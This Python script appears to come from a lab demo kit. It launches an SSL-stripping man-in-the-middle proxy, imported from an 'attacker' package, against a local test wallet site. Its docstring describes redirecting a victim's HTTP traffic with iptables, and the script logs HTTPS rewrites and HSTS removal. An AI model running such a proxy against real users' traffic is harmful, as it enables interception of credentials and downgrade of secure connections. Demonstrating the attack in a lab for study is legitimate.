#!/usr/bin/env python3
"""Run the REAL strip proxy from the attacker tool, standalone -- LOCAL demo only.

In the full Kali chain you do NOT run this: the attacker tool's ssl_strip worker
runs the same engine for you and iptables REDIRECTs the victim's :80 traffic in.
This wrapper is only so you can watch the strip on one machine, with the victim
(browser or victim.py) pointed straight at the proxy.

Env: TARGET_HOST, UPSTREAM_HOST, UPSTREAM_PORT, LISTEN_PORT, UPSTREAM_TLS.
"""
from __future__ import annotations

import os
import sys
import threading

# Import the production engine from the attacker package (../attacker).
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "attacker"))
from attack.workers.strip_engine import StripParams, run_strip_proxy  # noqa: E402

DIM, R, X = "\033[2m", "\033[31m", "\033[0m"


def main():
    params = StripParams(
        listen_host="127.0.0.1",
        listen_port=int(os.environ.get("LISTEN_PORT", "10000")),
        target_host=os.environ.get("TARGET_HOST", "wallet.lab.test"),
        upstream_host=os.environ.get("UPSTREAM_HOST", "127.0.0.1"),
        upstream_port=int(os.environ.get("UPSTREAM_PORT", "8443")),
        upstream_tls=os.environ.get("UPSTREAM_TLS", "1") == "1",
        verify_upstream=False,
        accept_timeout_s=0.3,
        io_timeout_s=5.0,
    )

    def on_strip(ev):
        print(f"{R}[strip]{X} {ev.host}{ev.path}  "
              f"rewrites={ev.n_rewrites} hsts_removed={ev.hsts_removed}", flush=True)

    print(f"{DIM}[strip] proxy on 127.0.0.1:{params.listen_port} -> "
          f"TLS {params.upstream_host}:{params.upstream_port} "
          f"(target {params.target_host}){X}")
    stop = threading.Event()
    try:
        run_strip_proxy(params, stop, lambda: None, on_strip, None)
    except KeyboardInterrupt:
        stop.set()


if __name__ == "__main__":
    main()
